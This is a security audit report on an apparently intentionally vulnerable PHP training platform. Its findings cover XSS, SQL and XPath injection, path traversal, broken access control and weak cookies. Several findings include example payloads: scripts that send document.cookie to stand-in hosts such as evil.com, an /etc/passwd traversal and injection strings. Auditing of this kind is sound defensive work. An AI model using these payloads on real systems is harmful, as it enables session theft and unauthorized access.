
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` is interpolated directly into the HTML response (line 73), and `$resource`, taken verbatim from `$_POST['resource']` (line 69), is likewise concatenated unescaped into the page content appended at line 87. Neither value is passed through an output-encoding function (e.g., `htmlspecialchars`). An attacker can submit a crafted POST request with `user` or `resource` containing `<script>...</script>` or an `<img onerror=...>` payload; the server reflects the payload into the generated `<h4>` block, causing script execution in the victim's browser. Since the injection is server-side within the authenticated application context, a phishing link/auto-submitting form can hijack the victim's session, steal cookies, or perform actions on their behalf (persistent privilege actions like `reset` depend on the framework's session). Both injection points (`$_POST['user']` and `$resource`) are exploitable, even though `$resource` is also passed to the RBAC check — the check fails safely for unknown resources but the string is still echoed afterwards.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on Delete action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` action is only hidden from non-admin users in the UI (`showScreen2()` renders the Delete button only for `admin`, lines 191-197). The server-side handler performs **no role check** before executing the deletion — any authenticated user (including a low-privileged `employee` or `manager`) can send a crafted POST request with `action=Delete` and an arbitrary `user` id to delete any account in the system. The authorization decision is enforced entirely by the client-side presentation (business layer access control flaw), which is trivially bypassed by tampering the POST body. Impact: unauthorized destruction of any user record.

### [MEDIUM] Insecure direct object reference in View action exposing sensitive PII
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-88` (and `205`)
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` fetches and renders the profile of whatever user id is supplied in `$_POST['user']` with **no verification that the logged-in user is authorized to view it**. Although the UI restricts which users appear in the dropdown for each role (employees only see their own id at line 169), the server accepts any id. A low-privileged user can tamper the POST parameter to enumerate other users and retrieve their street, city, phone, salary, credit card number, and card limit.

### [LOW] Passwords stored and compared in plaintext (hardcoded credentials in seed data)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263-267` (and `305-322`)
- **CWE**: CWE-256
- **Evidence**:
```
private function validateLogin($user, $pass)
{
    $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
    return (count($userResult) > 0 ? 1: 0);
}
```
```
'('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
```
- **Explanation**: User passwords are stored in the database in cleartext (seeded at lines 305-322 with the plaintext values `'larry'`, `'curly'`, etc.) and authentication is performed by direct plaintext comparison in SQL. Anyone with read access to the database (e.g., via SQL injection elsewhere, backups, or logs) obtains every user's password, and the hardcoded plaintext credentials in source allow direct login to any role, including `admin`. Passwords should be salted and hashed (e.g., `password_hash`).

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication: exception handler grants access without valid credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288 (Authentication Bypass Using Alternate Path) / CWE-755 (Improper Handling of Exceptional Conditions)
- **Evidence**:
```php
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session value is saved with `saveSessionData(self::SESSION_NAME, $_POST['username'])` (line 76) *before* credentials are validated. If evaluating the credentials throws an exception — e.g., the attacker simply omits the `password` parameter so `$_POST['password']` triggers an undefined-index error converted to an exception (the lesson hints explicitly say "Try removing a parameter ENTIRELY") — the `catch` block runs, the session is never deleted, and the login is treated as successful (`setCompleted(true)`). The attacker is then authenticated for that session without knowing any password. The security decision (session deletion on failure) must happen outside the risky code path; here a forced error bypasses it entirely.

### [MEDIUM] Reflected/stored XSS via unescaped username echoed into welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` originates directly from `$_POST['username']` (line 76) and is inserted into the HTML response without `htmlspecialchars()` or any output encoding. An attacker submits `username=<script>document.location='https://evil.example/?c='+document.cookie</script>` and no `password` parameter; the fail-open path (above) persists the value in the session, so the attacker-controlled script is rendered in the "Welcome" message. Any user viewing that authenticated session page executes the payload. Because the value persists in session data, it also behaves as stored XSS within the session.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Forced Browsing — Unauthenticated Access to Sensitive Configuration Page (CWE-425)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-425
- **Evidence**:
```
        if (preg_match("#/conf$#", $_REQUEST['__r'])) {
            $this->setCompleted(true);
            $this->showConfig();
        }
```
- **Explanation**: The application decides whether to expose the configuration page solely based on the request URL (`$_REQUEST['__r']`), with no authentication, authorization, or session check whatsoever. Any unauthenticated attacker who directly requests a URL ending in `/conf` (e.g., `/app/config/conf`) reaches the sensitive configuration page ("You can reset the admin password") simply by guessing or enumerating the URL, bypassing the intended navigation flow entirely. The impact is unauthorized access to an administrative function — in this case a page advertising the ability to reset the admin password — demonstrating a classic Direct Request / forced browsing flaw that would lead to a full account takeover on a real deployment.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The valid username, the answer to the secret question, and the account password are hardcoded in plaintext in the source. Anyone with access to the codebase (or a leaked repository) obtains valid credentials for the `admin` account without any attack. Secrets should be stored hashed (e.g., `password_hash`) in a properly secured configuration store, never committed to source control.

### [HIGH] Insecure password-recovery flow discloses the actual password with no rate limiting
- **File**: `challenges/single/ForgotPassword/index.php:73-82`
- **CWE**: CWE-640 (and CWE-307 for the missing lockout/rate limiting)
- **Evidence**:
```php
if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
    // If the submission is correct
    $this->setCompleted(true);
    ...
    //Show the password
    $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
    $this->htmlContent .= $message;
} else {
    //Invalid combination
    $this->addErrorMessage("Invalid Request.");
}
```
- **Explanation**: The "forgot password" mechanism authenticates the user solely by a username plus the answer to a low-entropy secret question (a favorite color — a handful of possible values). There is no lockout, CAPTCHA, or rate limiting, so an attacker can brute-force the secret answer in a handful of requests. On success the code reveals the account's real password in the HTTP response instead of forcing a reset, giving the attacker full, persistent access to the `admin` account. A secure flow must never disclose the existing password; it should issue a single-use, time-limited reset token via a verified out-of-band channel and enforce attempt throttling.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without HTTPOnly flag (CWE-1004)
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` — named and formatted to look like a session token (`SESSION-123456678`) — is set with the `httponly` flag explicitly `false`. Any XSS on the page can exfiltrate it via `document.cookie` (e.g., `new Image().src="http://evil/?c="+document.cookie`). Severity is tempered because the value is a hardcoded, non-sensitive constant used for lesson demonstration; in a real application this pattern would expose session cookies to theft (HIGH/CRITICAL).

### [LOW] Lesson completion via unvalidated user-controlled POST parameter (CWE-804 / broken access control)
- **File**: `challenges/single/HTTPOnly/index.php:81-83`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```php
// If the submission is correct
if (isset($_POST['success'])) {
     $this->setCompleted(true);
}
```
- **Explanation**: Completion of the lesson is granted whenever a POST parameter `success` is present, with no verification that the underlying task (enabling the HTTPOnly flag) was actually performed. Any user can send `POST ... HTTP/1.1` with body `success=1` (e.g., via curl or a crafted cross-domain form POST, since no CSRF token is checked) to mark the lesson as completed, bypassing the intended challenge entirely. Impact is limited to the integrity of the training platform's progress tracking.

## challenges/single/HiddenFields/index.php

### [HIGH] Parameter tampering via client-controlled hidden price field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-471 (Modification of Assumed-Immutable Data (MAID))
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The server takes the product price directly from user-supplied POST data (`$_POST['price']`, originally a hidden HTML form field) and uses it to compute the amount charged to the credit card, with no server-side price lookup or validation. An attacker can intercept the request (e.g., with a proxy or by editing the hidden field) and submit any value such as `price=1`, causing the application to charge an arbitrary amount — here a price below 3000 also marks the challenge as completed, demonstrating the tampering succeeded. In a real e-commerce context this is a direct financial-integrity flaw: prices must be derived server-side from a trusted source (e.g., a product catalog keyed by product ID), never from client input.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `username` parameter is URL-decoded and then appended directly into the HTML page without any output encoding (`htmlspecialchars`) or sanitization. An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` (or an `<img src=x onerror=...>` tag) as `username`, and it will be rendered and executed in the browser of any user who views the page result. Since the injection is stored into `$this->htmlContent` and rendered by the lesson framework, this is a straightforward reflected XSS allowing session hijacking, credential theft, or defacement in the context of the application's origin. The `str_replace("\n", "<br>", ...)` call deliberately injects user data as raw HTML, confirming that no output encoding is applied anywhere in the rendering pipeline.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The user-controlled value `$_POST['station']` (passed as `$id` at line 106) is concatenated directly into the SQL query without parameterization or integer casting. An attacker can submit `101 OR 1 = 1` to return all rows, or use stacked/unions depending on the `jf::SQL` wrapper to dump or manipulate other database tables. Since the query result is rendered back to the user, data exfiltration is straightforward. Even though this is an intentionally vulnerable training lesson, the flaw is real and exploitable by any user with access to the challenge endpoint.

### [MEDIUM] Reflected XSS by echoing unvalidated POST input
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is interpolated directly into the HTML output without `htmlspecialchars()` or any output encoding. An attacker can craft a POST (e.g., via a CSRF-form auto-submitted from an attacker-controlled page) with `station=<script>document.location='http://evil/?c='+document.cookie</script>` to execute JavaScript in the victim's session context, enabling session hijacking or defacement of the lesson page.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via unsanitized `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory path with no canonicalization, allow-listing, or check that the resulting path stays inside `$allowedDir`. An attacker can POST `file=../../../../../../etc/passwd` (or any other path) and `file_get_contents()` will read and render the contents of any file readable by the web server user, e.g. configuration files, `.env` secrets, or application source code containing credentials. The lesson only marks completion when the filename contains `/` (line 95), which itself confirms there is no traversal defense. Note that the check uses `strpos(...) != false`, which even fails to match filenames starting with `/` at position 0 — but the file-read vulnerability exists regardless of that completion check.

### [MEDIUM] Reflected XSS via unsanitized `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The user-controlled `file` parameter is inserted into the HTML response without `htmlspecialchars()` or any other output encoding. A request such as `file=<img src=x onerror=alert(document.cookie)>` (a value that does not exist as a file is not required — a valid traversal path with HTML appended also works once `file_exists` passes, or any value can be placed in the `<option>` list if reflected elsewhere) causes attacker-controlled JavaScript to execute in the victim's browser in the context of the application's origin, enabling session hijacking, credential theft, or CSRF-style actions against the logged-in user.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unsanitized email content echoed in stage 2
- **File**: `challenges/single/SessionFixation/index.php:79,148`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: The only validation applied to the attacker-controlled `$_POST['content']` at line 76 is `strpos($_POST['content'], '?SID=')`, which merely requires the string `?SID=` to appear somewhere in the input. Anything else — including `<script>`, `<img onerror=...>`, or event-handler payloads — is stored in the session and later concatenated directly into `$this->htmlContent` (line 148) without any HTML-encoding. An attacker submits an "email" such as `<script>document.location='http://evil/?c='+document.cookie</script>?SID=x`, and the payload executes in the browser of any user who reaches stage 2 (including the victim's own session when replaying the lesson), allowing session cookie theft or actions performed in the context of the victim's session.

### [LOW] Reflected XSS via unvalidated Host header injected into HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```php
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is derived directly from the attacker-controlled `Host` request header and is inserted verbatim into an HTML attribute delimited by single quotes. A request with `Host: x'onmouseover='alert(document.cookie)` causes the quote to break out of the `href` attribute and inject an event handler, resulting in reflected XSS. There is no validation or encoding of the header value.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: The login check at line 89 (`$_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD`) is performed against plaintext credentials hardcoded in the source. Anyone with access to the codebase (or the published repository) learns valid credentials for the lesson's login stage, bypassing the intended exercise and, if the same constants were reused in a real deployment, gaining access to that account.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak, reversible custom encoding of authentication cookie allows session forgery
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature) / CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The "authenticator" is just the username concatenated with the hardcoded salt `"12345"`, transformed by a trivially reversible Caesar shift (+1 per character) and a string reverse. There is no secret server-side key, no MAC, and no session token — the entire cookie value is deterministic and attacker-computable. An attacker simply computes `strrev(shift(+1, "alice12345"))` offline and sends it as the `AuthCookie` cookie, gaining full authentication as `alice` without any credentials. The comparison at lines 91–95 accepts any client-supplied cookie matching these forgeable values, which is a complete authentication bypass. Properly signed tokens (e.g., HMAC with a server-side secret, or server-side sessions) should be used instead.

### [MEDIUM] Hardcoded credentials used for authentication
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Evidence (usage)**:
```
if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Valid usernames and passwords are hardcoded in source (and each account's password is identical to its username), and the same static "salt" used in cookie generation is hardcoded. Anyone with access to the source (or the cookie scheme) can log in as any user. Credentials should be stored as salted hashes in a secure store, never as plaintext constants in code.

### [LOW] Session cookie set without Secure/HttpOnly flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The authentication cookie is emitted without `secure` or `httponly` attributes, so it can be read by client-side scripts (facilitating exfiltration via XSS elsewhere) and transmitted over plaintext HTTP, enabling interception via man-in-the-middle attacks. The cookie should be set with `secure`, `httponly`, and an explicit `path`/`SameSite` policy.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The user-supplied `$_POST['username']` and `$_POST['pass']` values are concatenated directly into an XPath query without any sanitization or parameterization. An attacker can submit a payload such as `username = ' or '1'='1` (with any password) to break out of the string literal and make the predicate always true, causing `count($employees)` to exceed 1 and marking the lesson as completed, as well as dumping all employee records (login IDs, account numbers, salaries) into the response. This bypasses the authentication check and leaks sensitive data from the XML file. The vulnerability is exploitable by any user able to reach the lesson page, since the injected values come straight from POST parameters into `SimpleXMLElement::xpath()`.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped user input in error message
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML string without any output encoding (`htmlspecialchars`, template escaping) and appended to the page content. Because the validation branch is reached whenever the input is not a 3-digit number, an attacker can submit `pin=<script>document.location='https://evil.example/?c='+document.cookie</script>` (or an `<img onerror=...>` payload) and have arbitrary JavaScript execute in the victim's browser when the response is rendered. Impact includes session hijacking via cookie theft, credential capture (the lesson's own hints reference stealing the JSESSIONID and the credit card form field), and performing actions in the authenticated victim's session. The `is_numeric()` check does not mitigate this, since non-numeric payloads by definition fall into the vulnerable error branch.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unsanitized message output
- **File**: `challenges/single/XSS2/index.php:78` (input at line 65)
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
```
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied `$_POST['message']` is persisted to the database via `addMessage()` with no input validation or output encoding. When messages are later rendered (line 78), the stored value is concatenated directly into HTML without `htmlspecialchars()` or any escaping. An attacker can submit a payload such as `<script>document.location='//evil.com/?c='+document.cookie</script>`, which is then executed in the browser of every user (including administrators) who views the lesson page. Because the payload is stored server-side, it delivers a persistent attack on all subsequent visitors, enabling session hijacking, credential theft, or malicious redirects. (Note: the parameterized SQL in `addMessage()` correctly prevents SQL injection; only the output-encoding flaw is at issue.)

## challenges/single/XSS3/index.php

### [HIGH] Reflected XSS via unsanitized `$_POST['message']`
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: User-controlled input from the `message` POST parameter is passed directly to `addMessage()` without any escaping or sanitization (no `htmlspecialchars()`, `htmlentities()`, or output encoding). If `addMessage()` echoes the value back into the rendered page (as the lesson's own hints suggest, since it demonstrates DOM XSS), an attacker can inject arbitrary JavaScript, e.g. `message=<script>document.location='http://evil.com/?c='+document.cookie</script>`. This enables session hijacking, cookie theft, credential harvesting, and defacement for any user who views the attacker-crafted request or a crafted link that triggers the POST (e.g., via auto-submitting form). Since this is part of a security-training platform, the XSS payload could also run in the context of the trainer's/administrator's session, potentially allowing lesson-state manipulation via the unauthenticated `success`/`submit` POST handlers.
